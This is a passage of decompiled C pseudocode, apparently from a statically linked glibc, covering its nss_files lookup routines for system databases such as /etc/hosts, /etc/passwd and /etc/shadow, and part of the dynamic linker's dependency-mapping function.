      lVar8 = 0;
      iVar2 = 0;
      plVar9 = plVar10;
LAB_004dae83:
      if (*plVar9 != 0) {
        lVar8 = (long)iVar2;
        do {
          lVar8 = lVar8 + 1;
        } while (plVar10[lVar8] != 0);
      }
      plVar10 = plVar10 + lVar8 + 1;
      if (param_4 < (ulong)((long)plVar10 - (long)param_3)) {
        FUN_004200d0("buflen >= bufferend - buffer","nss_files/files-hosts.c",0x1b1,
                     "_nss_files_gethostbyname4_r");
      }
      if (local_50[1] != 0) {
        FUN_004200d0("result.h_addr_list[1] == NULL","nss_files/files-hosts.c",0x1ba,
                     "_nss_files_gethostbyname4_r");
      }
      param_4 = param_4 - ((long)plVar10 - (long)param_3);
      puVar6 = (undefined8 *)*local_70;
      if (puVar6 == (undefined8 *)0x0) {
        uVar5 = (ulong)(-(int)plVar10 & 7);
        if ((param_4 <= uVar5) || (param_4 - uVar5 < 0x28)) {
          iVar2 = -2;
          *param_5 = 0x22;
          *param_6 = 0xffffffff;
          goto LAB_004db00f;
        }
        puVar6 = (undefined8 *)(uVar5 + (long)plVar10);
        param_4 = (param_4 - uVar5) - 0x28;
        plVar10 = puVar6 + 5;
        *local_70 = (long)puVar6;
      }
      *puVar6 = 0;
      if (bVar1) {
        uVar7 = 0;
      }
      lVar8 = *local_70;
      *(undefined8 *)(lVar8 + 8) = uVar7;
      uVar7 = *local_50;
      *(undefined4 *)(lVar8 + 0x10) = local_58;
      thunk_FUN_0043e600(lVar8 + 0x14,uVar7,(long)local_54);
      local_70 = (long *)*local_70;
      *(undefined4 *)((long)local_70 + 0x24) = 0;
      if ((DAT_00563fa0 & 0x10) == 0) goto LAB_004db00a;
      bVar1 = true;
      param_3 = plVar10;
    } while( true );
  }
  if (*(int *)(in_FS_OFFSET + -0x18) == 0xb) {
    iVar2 = -2;
    *param_5 = 0xb;
    *param_6 = 2;
  }
  else {
    iVar2 = -1;
    *param_5 = *(int *)(in_FS_OFFSET + -0x18);
    *param_6 = 1;
  }
LAB_004dafb0:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar2;
LAB_004db00a:
  iVar2 = 1;
LAB_004db00f:
  FUN_0042b970(lVar4);
  goto LAB_004dafb0;
}

// ---- FUN_004dbb30 @ 004dbb30 ----

void FUN_004dbb30(void)

{
  FUN_004eac10(4,"/etc/networks");
  return;
}

// ---- FUN_004dbb60 @ 004dbb60 ----

ulong FUN_004dbb60(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4,
                  undefined4 *param_5)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  ulong uVar6;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar6 = FUN_004eaa90(&local_50,4,"/etc/networks");
  if ((int)uVar6 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      uVar5 = 0xfffffffe;
      *param_5 = 0xffffffff;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar3 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar3 == 2) {
          *param_5 = 1;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          uVar5 = 0;
          goto LAB_004dbc61;
        }
        if (iVar3 != 0) break;
        uVar4 = FUN_004db7c0(param_2,param_1,param_2,param_3,param_4);
        iVar3 = FUN_004eae40(uVar2,local_48,uVar4);
        if (iVar3 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          uVar5 = 1;
          goto LAB_004dbc61;
        }
      } while (iVar3 == 0x16);
      *param_4 = iVar3;
      *param_5 = 0xffffffff;
      uVar5 = (iVar3 != 0x22) - 2;
    }
LAB_004dbc61:
    FUN_004eabf0(local_50);
    uVar6 = (ulong)uVar5;
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar6;
}

// ---- FUN_004dc2c0 @ 004dc2c0 ----

void FUN_004dc2c0(void)

{
  FUN_004ead10(5);
  return;
}

// ---- FUN_004dc2d0 @ 004dc2d0 ----

int FUN_004dc2d0(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,5,"/etc/protocols",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dc3ce;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004dc040(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dc3ce;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004dc3ce:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004dc760 @ 004dc760 ----

int FUN_004dc760(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,6,"/etc/passwd",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dc85e;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004eb840(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dc85e;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004dc85e:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004dcee0 @ 004dcee0 ----

int FUN_004dcee0(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,8,"/etc/services",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dcfde;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004dcbe0(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dcfde;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004dcfde:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004dd3e0 @ 004dd3e0 ----

int FUN_004dd3e0(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,9,"/etc/gshadow",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dd4de;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004eb400(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dd4de;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004dd4de:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004dd6f0 @ 004dd6f0 ----

int FUN_004dd6f0(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,10,"/etc/shadow",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dd7ee;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004ebba0(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004dd7ee;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004dd7ee:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004ddc70 @ 004ddc70 ----

int FUN_004ddc70(undefined8 param_1,undefined8 param_2,ulong param_3,int *param_4)

{
  undefined4 uVar1;
  undefined8 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  long in_FS_OFFSET;
  undefined8 *local_50;
  undefined8 local_48;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = FUN_004eaa90(&local_50,7,"/etc/rpc",param_4,0);
  if (iVar3 == 1) {
    if (param_3 < 2) {
      *param_4 = 0x22;
      iVar3 = -2;
    }
    else {
      uVar2 = *local_50;
      uVar1 = *(undefined4 *)(in_FS_OFFSET + -0x18);
      do {
        iVar4 = FUN_004eaea0(uVar2,param_2,param_3,&local_48);
        if (iVar4 == 2) {
          iVar3 = 0;
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004ddd6e;
        }
        if (iVar4 != 0) break;
        uVar5 = FUN_004dd9e0(param_2,param_1,param_2,param_3,param_4);
        iVar4 = FUN_004eae40(uVar2,local_48,uVar5);
        if (iVar4 == 0) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar1;
          goto LAB_004ddd6e;
        }
      } while (iVar4 == 0x16);
      *param_4 = iVar4;
      iVar3 = (iVar4 != 0x22) - 2;
    }
LAB_004ddd6e:
    FUN_004eabf0(local_50);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return iVar3;
}

// ---- FUN_004de5d0 @ 004de5d0 ----
void FUN_004de5d0(long *param_1,long *param_2,uint param_3,undefined4 param_4,undefined4 param_5)

{
  uint *puVar1;
  undefined8 *puVar2;
  byte bVar3;
  short sVar4;
  uint *puVar5;
  undefined8 uVar6;
  char cVar7;
  uint uVar8;
  int iVar9;
  undefined8 *puVar10;
  ulong uVar11;
  char *pcVar12;
  long lVar13;
  long *plVar14;
  int *piVar15;
  uint *puVar16;
  uint *puVar17;
  long lVar18;
  ulong uVar19;
  long *plVar20;
  ulong uVar21;
  int *piVar22;
  undefined1 *puVar23;
  undefined1 *puVar24;
  undefined1 *puVar25;
  undefined1 *puVar26;
  int *piVar27;
  long *plVar28;
  uint uVar29;
  undefined4 uVar30;
  long *plVar31;
  uint uVar32;
  ulong *puVar33;
  char *pcVar34;
  long in_FS_OFFSET;
  bool bVar35;
  undefined1 auStack_508 [8];
  int *local_500;
  long *local_4f8;
  int *local_4f0;
  long *local_4e8;
  int *local_4e0;
  undefined4 local_4d4;
  long *local_4d0;
  long *local_4c8;
  uint *local_4c0;
  int *local_4b8;
  long *local_4b0;
  long *local_4a8;
  long *local_4a0;
  undefined1 local_498 [8];
  long local_490;
  long *local_478;
  undefined4 local_470;
  undefined4 local_46c;
  long *local_468;
  char *local_460;
  long local_458;
  long *local_448;
  undefined8 local_440;
  long local_438 [129];
  
  uVar19 = (ulong)(param_3 + 2) * 0x18 + 0x17;
  puVar24 = auStack_508;
  local_4c8 = (long *)CONCAT44(local_4c8._4_4_,param_4);
  puVar23 = auStack_508;
  puVar25 = auStack_508;
  while (puVar23 != auStack_508 + -(uVar19 & 0xfffffffffffff000)) {
    puVar24 = puVar25 + -0x1000;
    *(undefined8 *)(puVar25 + -8) = *(undefined8 *)(puVar25 + -8);
    puVar23 = puVar25 + -0x1000;
    puVar25 = puVar25 + -0x1000;
  }
  uVar19 = (ulong)((uint)uVar19 & 0xff0);
  lVar18 = -uVar19;
  puVar25 = puVar24 + lVar18;
  if (uVar19 != 0) {
    *(undefined8 *)(puVar24 + -8) = *(undefined8 *)(puVar24 + -8);
  }
  bVar3 = *(byte *)((long)param_1 + 0x354);
  piVar27 = (int *)((ulong)(puVar24 + lVar18 + 0xf) & 0xfffffffffffffff0);
  *piVar27 = 0;
  *(long **)(piVar27 + 2) = param_1;
  *(int **)(piVar27 + 4) = piVar27 + 6;
  *(byte *)((long)param_1 + 0x354) = bVar3 & 0x3f | 0x40;
  if (param_3 == 0) {
    local_4c0._0_4_ = 1;
    local_4b8 = piVar27;
    plVar14 = param_1;
  }
  else {
    local_4c0._0_4_ = param_3 + 1;
    uVar19 = 1;
    piVar15 = piVar27 + 6;
    do {
      uVar8 = (int)uVar19 + 1;
      uVar19 = (ulong)uVar8;
      lVar18 = *param_2;
      *piVar15 = 0;
      param_2 = param_2 + 1;
      *(long *)(piVar15 + 2) = lVar18;
      *(int **)(piVar15 + 4) = piVar27 + uVar19 * 6;
      *(byte *)(lVar18 + 0x354) = *(byte *)(lVar18 + 0x354) & 0x3f | 0x40;
      piVar15 = piVar15 + 6;
    } while ((uint)local_4c0 != uVar8);
    local_4b8 = piVar27 + (ulong)param_3 * 6;
    plVar14 = *(long **)(piVar27 + 2);
  }
  local_4b8[4] = 0;
  local_4b8[5] = 0;
  local_4e8 = local_438;
  local_440 = 0x400;
  local_4f8 = (long *)CONCAT44(local_4f8._4_4_,*(undefined4 *)(in_FS_OFFSET + -0x18));
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 0;
  local_4f0 = piVar27;
  local_4d4 = param_5;
  local_4d0 = param_1;
  local_448 = local_4e8;
  do {
    lVar18 = plVar14[0x5f];
    *piVar27 = 1;
    if (lVar18 == 0) {
      plVar28 = (long *)0x0;
      if (((plVar14[0x80] == 0) && (local_4d0 != plVar14)) &&
         (sVar4 = *(short *)((long)plVar14 + 0x2f2), sVar4 != 0)) {
        *(undefined8 *)(puVar25 + -8) = 0x4df200;
        cVar7 = FUN_0043e3f0(&local_448,sVar4,8);
        plVar28 = local_448;
        if (cVar7 == '\0') {
          lVar18 = local_4d0[1];
          *(undefined8 *)(puVar25 + -8) = 0x4df642;
          FUN_004b1c30(0xc,lVar18,0,"cannot allocate dependency buffer");
        }
      }
    }
    else {
      plVar28 = (long *)0x0;
    }
    if (((plVar14[9] != 0) || (plVar14[0x44] != 0)) || (uVar19 = 0, plVar14[0x42] != 0)) {
      local_468 = *(long **)(plVar14[0xd] + 8);
      if ((*(byte *)((long)plVar14 + 0x356) & 0x20) != 0) {
        local_468 = (long *)((long)local_468 + *plVar14);
      }
      local_470 = (int)local_4c8;
      puVar33 = (ulong *)plVar14[2];
      local_46c = local_4d4;
      uVar11 = *puVar33;
      local_478 = plVar14;
      if (uVar11 == 0) {
        uVar19 = 0;
      }
      else {
        uVar19 = 0;
        local_500 = piVar27;
        local_4e0 = piVar27;
        local_4b0 = plVar28;
        local_4a8 = local_468;
        do {
          if (uVar11 == 1) {
            pcVar34 = (char *)((long)local_4a8 + puVar33[1]);
            *(undefined8 *)(puVar25 + -8) = 0x4de8fd;
            lVar18 = FUN_00467000(pcVar34);
            pcVar12 = pcVar34;
            if (lVar18 != 0) {
              if (DAT_00550a58 != 0) {
                *(undefined8 *)(puVar25 + -8) = 0x4df624;
                FUN_004b1c30(0,pcVar34,0,"DST not allowed in SUID/SGID programs");
              }
              *(undefined8 *)(puVar25 + -8) = 0x4de91f;
              local_4a0 = (long *)thunk_FUN_0043ec50(pcVar34);
              if (plVar14[0x71] == 0) {
                if (*(char *)plVar14[1] != '\0') {
                  *(undefined8 *)(puVar25 + -8) = 0x4df661;
                  FUN_004200d0("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c",0xe4,
                               "_dl_map_object_deps");
                }
                *(undefined8 *)(puVar25 + -8) = 0x4deb12;
                lVar13 = FUN_0046b2e0();
                plVar14[0x71] = lVar13;
                if (0xfffffffffffffffd < lVar13 - 1U) goto LAB_004dead0;
                *(undefined8 *)(puVar25 + -8) = 0x4deb2b;
                uVar11 = thunk_FUN_0043ec50(lVar13);
              }
              else if (plVar14[0x71] == -1) {
LAB_004dead0:
                uVar11 = 0;
              }
              else {
                *(undefined8 *)(puVar25 + -8) = 0x4de945;
                uVar11 = thunk_FUN_0043ec50();
              }
              uVar21 = DAT_00563d48;
              if (DAT_00563d48 < 0x14) {
                uVar21 = 0x14;
              }
              if (uVar21 < uVar11) {
                uVar21 = uVar11;
              }
              uVar11 = (uVar21 - 4) * lVar18 + 0x17 + (long)local_4a0;
              for (puVar24 = puVar25; puVar24 != puVar25 + -(uVar11 & 0xfffffffffffff000);
                  puVar24 = puVar24 + -0x1000) {
                *(undefined8 *)(puVar24 + -8) = *(undefined8 *)(puVar24 + -8);
              }
              uVar11 = (ulong)((uint)uVar11 & 0xff0);
              lVar18 = -uVar11;
              puVar25 = puVar24 + lVar18;
              if (uVar11 != 0) {
                *(undefined8 *)(puVar24 + -8) = *(undefined8 *)(puVar24 + -8);
              }
              *(undefined8 *)(puVar24 + lVar18 + -8) = 0x4de9c4;
              pcVar12 = (char *)FUN_00467130(plVar14,pcVar34,
                                             (ulong)(puVar24 + lVar18 + 0xf) & 0xfffffffffffffff0);
              if (*pcVar12 == '\0') {
                puVar25 = puVar24 + lVar18;
                if (((byte)DAT_00563d44 & 1) != 0) {
                  *(undefined8 *)(puVar24 + lVar18 + -8) = 0x4deafa;
                  FUN_0046bbf0("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                               ,pcVar34);
                  puVar25 = puVar24 + lVar18;
                }
                goto LAB_004dea91;
              }
            }
            *(undefined8 *)(puVar25 + -8) = 0x4de9ee;
            local_460 = pcVar12;
            iVar9 = FUN_004b1c90(local_498,FUN_004de580,&local_478);
            if (local_490 != 0) {
LAB_004dec58:
              if (iVar9 == 0) {
                iVar9 = -1;
              }
              goto LAB_004dec7a;
            }
            puVar24 = puVar25;
            if (*(byte *)(local_458 + 0x354) < 0x40) {
              puVar24 = puVar25 + -0x20;
              *(undefined8 *)(puVar25 + -8) = *(undefined8 *)(puVar25 + -8);
              local_4c0 = (uint *)CONCAT44(local_4c0._4_4_,(uint)local_4c0 + 1);
              piVar27 = (int *)((ulong)(puVar25 + -0x11) & 0xfffffffffffffff0);
              *(long *)(piVar27 + 2) = local_458;
              *piVar27 = 0;
              piVar27[4] = 0;
              piVar27[5] = 0;
              *(int **)(local_4b8 + 4) = piVar27;
              *(byte *)(local_458 + 0x354) = *(byte *)(local_458 + 0x354) & 0x3f | 0x40;
              local_4b8 = piVar27;
            }
            puVar25 = puVar24;
            if (local_4b0 != (long *)0x0) {
              local_4b0[uVar19] = local_458;
              uVar19 = (ulong)((int)uVar19 + 1);
            }
          }
          else if ((uVar11 & 0xfffffffffffffffd) == 0x7ffffffd) {
            pcVar34 = (char *)((long)local_4a8 + puVar33[1]);
            *(undefined8 *)(puVar25 + -8) = 0x4deb53;
            lVar18 = FUN_00467000(pcVar34);
            pcVar12 = pcVar34;
            if (lVar18 != 0) {
              if (DAT_00550a58 != 0) {
                *(undefined8 *)(puVar25 + -8) = 0x4df674;
                FUN_004b1c30(0,pcVar34,0,"DST not allowed in SUID/SGID programs");
              }
              *(undefined8 *)(puVar25 + -8) = 0x4deb77;
              local_4a0 = (long *)thunk_FUN_0043ec50(pcVar34);
              if (plVar14[0x71] == 0) {
                if (*(char *)plVar14[1] != '\0') {
                  *(undefined8 *)(puVar25 + -8) = 0x4df6aa;
                  FUN_004200d0("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-deps.c",0x10f
                               ,"_dl_map_object_deps");
                }
                *(undefined8 *)(puVar25 + -8) = 0x4df3f7;
                lVar13 = FUN_0046b2e0();
                plVar14[0x71] = lVar13;
                if (0xfffffffffffffffd < lVar13 - 1U) goto LAB_004df415;
                *(undefined8 *)(puVar25 + -8) = 0x4df410;
                uVar11 = thunk_FUN_0043ec50(lVar13);
              }
              else if (plVar14[0x71] == -1) {
LAB_004df415:
                uVar11 = 0;
              }
              else {
                *(undefined8 *)(puVar25 + -8) = 0x4deb9d;
                uVar11 = thunk_FUN_0043ec50();
              }
              uVar21 = DAT_00563d48;
              if (DAT_00563d48 < 0x14) {
                uVar21 = 0x14;
              }
              if (uVar11 <= uVar21) {
                uVar11 = uVar21;
              }
              uVar11 = (uVar11 - 4) * lVar18 + 0x17 + (long)local_4a0;
              for (puVar24 = puVar25; puVar24 != puVar25 + -(uVar11 & 0xfffffffffffff000);
                  puVar24 = puVar24 + -0x1000) {
                *(undefined8 *)(puVar24 + -8) = *(undefined8 *)(puVar24 + -8);
              }
              uVar11 = (ulong)((uint)uVar11 & 0xff0);
              lVar18 = -uVar11;
              puVar25 = puVar24 + lVar18;
              if (uVar11 != 0) {
                *(undefined8 *)(puVar24 + -8) = *(undefined8 *)(puVar24 + -8);
              }
              *(undefined8 *)(puVar24 + lVar18 + -8) = 0x4dec1a;
              pcVar12 = (char *)FUN_00467130(plVar14,pcVar34,
                                             (ulong)(puVar24 + lVar18 + 0xf) & 0xfffffffffffffff0);
              if (*pcVar12 == '\0') {
                if (*puVar33 == 0x7ffffffd) {
                  *(undefined8 *)(puVar24 + lVar18 + -8) = 0x4df6bd;
                  FUN_004b1c30(0,pcVar34,0,"empty dynamic string token substitution");
                }
                puVar25 = puVar24 + lVar18;
                if (((byte)DAT_00563d44 & 1) != 0) {
                  *(undefined8 *)(puVar24 + lVar18 + -8) = 0x4dec4f;
                  FUN_0046bbf0("cannot load auxiliary `%s\' because of empty dynamic string token substitution\n"
                               ,pcVar34);
                  puVar25 = puVar24 + lVar18;
                }
                goto LAB_004dea91;
              }
            }
            local_460 = pcVar12;
            if (((byte)DAT_00563d44 & 1) != 0) {
              pcVar34 = (char *)plVar14[1];
              if ((*pcVar34 == '\0') &&
                 (pcVar34 = *(char **)PTR_PTR_0054e9c0, pcVar34 == (char *)0x0)) {
                pcVar34 = "<main program>";
              }
              *(undefined8 *)(puVar25 + -8) = 0x4df5e5;
              FUN_0046bbf0("load auxiliary object=%s requested by file=%s\n",pcVar12,pcVar34);
            }
            *(undefined8 *)(puVar25 + -8) = 0x4df245;
            iVar9 = FUN_004b1c90(local_498,FUN_004de580,&local_478);
            if (local_490 == 0) {
              puVar26 = puVar25 + -0x20;
              *(undefined8 *)(puVar25 + -8) = *(undefined8 *)(puVar25 + -8);
              uVar6 = *(undefined8 *)(local_4e0 + 2);
              piVar27 = (int *)((ulong)(puVar25 + -0x11) & 0xfffffffffffffff0);
              *(undefined8 *)piVar27 = *(undefined8 *)local_4e0;
              *(undefined8 *)(piVar27 + 2) = uVar6;
              *(undefined8 *)(piVar27 + 4) = *(undefined8 *)(local_4e0 + 4);
              *local_4e0 = 0;
              *(long *)(local_4e0 + 2) = local_458;
              uVar11 = uVar19;
              if (local_4b0 != (long *)0x0) {
                uVar11 = (ulong)((int)uVar19 + 1);
                local_4b0[uVar19] = local_458;
              }
              piVar15 = piVar27;
              uVar19 = uVar11;
              if (*(byte *)(local_458 + 0x354) < 0x40) {
                local_4c0 = (uint *)CONCAT44(local_4c0._4_4_,(uint)local_4c0 + 1);
                *(int **)(local_4e0 + 4) = piVar27;
                *(byte *)(local_458 + 0x354) = *(byte *)(local_458 + 0x354) & 0x3f | 0x40;
                lVar18 = *(long *)(local_458 + 0x20);
              }
              else {
                do {
                  piVar22 = piVar15;
                  piVar15 = *(int **)(piVar22 + 4);
                  if (piVar15 == (int *)0x0) {
                    uVar6 = *(undefined8 *)(piVar27 + 2);
                    *(undefined8 *)local_4e0 = *(undefined8 *)piVar27;
                    *(undefined8 *)(local_4e0 + 2) = uVar6;
                    *(undefined8 *)(local_4e0 + 4) = *(undefined8 *)(piVar27 + 4);
                    puVar25 = puVar25 + -0x20;
                    goto LAB_004dea91;
                  }
                } while (*(long *)(piVar15 + 2) != local_458);
                *(int **)(local_4e0 + 4) = piVar27;
                if (*(int **)(piVar22 + 4) == local_4b8) {
                  local_4b8 = piVar22;
                }
                *(undefined8 *)(piVar22 + 4) = *(undefined8 *)(*(int **)(piVar22 + 4) + 4);
                lVar18 = *(long *)(local_458 + 0x20);
              }
              if (lVar18 != 0) {
                *(undefined8 *)(lVar18 + 0x18) = *(undefined8 *)(local_458 + 0x18);
              }
              if (*(long *)(local_458 + 0x18) != 0) {
                *(long *)(*(long *)(local_458 + 0x18) + 0x20) = lVar18;
              }
              lVar18 = *(long *)(piVar27 + 2);
              *(undefined8 *)(local_458 + 0x20) = *(undefined8 *)(lVar18 + 0x20);
              *(long *)(lVar18 + 0x20) = local_458;
              if (*(long *)(local_458 + 0x20) != 0) {
                *(long *)(*(long *)(local_458 + 0x20) + 0x18) = local_458;
              }
              bVar35 = local_4b8 == local_4e0;
              *(long *)(local_458 + 0x18) = lVar18;
              puVar25 = puVar25 + -0x20;
              local_4e0 = piVar27;
              if (bVar35) {
                puVar25 = puVar26;
                local_4b8 = piVar27;
              }
            }
            else {
              if (*puVar33 != 0x7ffffffd) goto LAB_004dec58;
              *(undefined8 *)(puVar25 + -8) = 0x4df604;
              FUN_004b2330(local_498);
            }
          }
LAB_004dea91:
          uVar11 = puVar33[2];
          puVar33 = puVar33 + 2;
          plVar28 = local_4b0;
          piVar27 = local_500;
        } while (uVar11 != 0);
      }
    }
    if (plVar28 != (long *)0x0) {
      iVar9 = (int)uVar19;
      plVar28[uVar19] = 0;
      local_4a0 = (long *)CONCAT44(local_4a0._4_4_,iVar9);
      *(undefined8 *)(puVar25 + -8) = 0x4de7d0;
      local_4a8 = plVar28;
      puVar10 = (undefined8 *)FUN_0043c4b0((ulong)(iVar9 * 2 + 3) << 3);
      if (puVar10 == (undefined8 *)0x0) {
        plVar14 = local_4d0;
        if (local_448 != local_4e8) {
          local_4a0 = local_4d0;
          *(undefined8 *)(puVar25 + -8) = 0x4df6e0;
          FUN_0043c9f0(local_448,local_4a8);
          plVar14 = local_4a0;
        }
        lVar18 = plVar14[1];
        *(undefined8 *)(puVar25 + -8) = 0x4df6fe;
        FUN_004b1c30(0xc,lVar18,0,"cannot allocate dependency list");
      }
      *puVar10 = plVar14;
      *(undefined8 *)(puVar25 + -8) = 0x4de7f7;
      thunk_FUN_0043e600(puVar10 + 1,local_4a8,(ulong)(iVar9 + 1) * 8);
      *(undefined8 *)(puVar25 + -8) = 0x4de817;
      thunk_FUN_0043e600(puVar10 + ((uint)local_4a0 + 2),puVar10,(ulong)(iVar9 + 1) * 8);
      plVar14[0x80] = (long)puVar10;
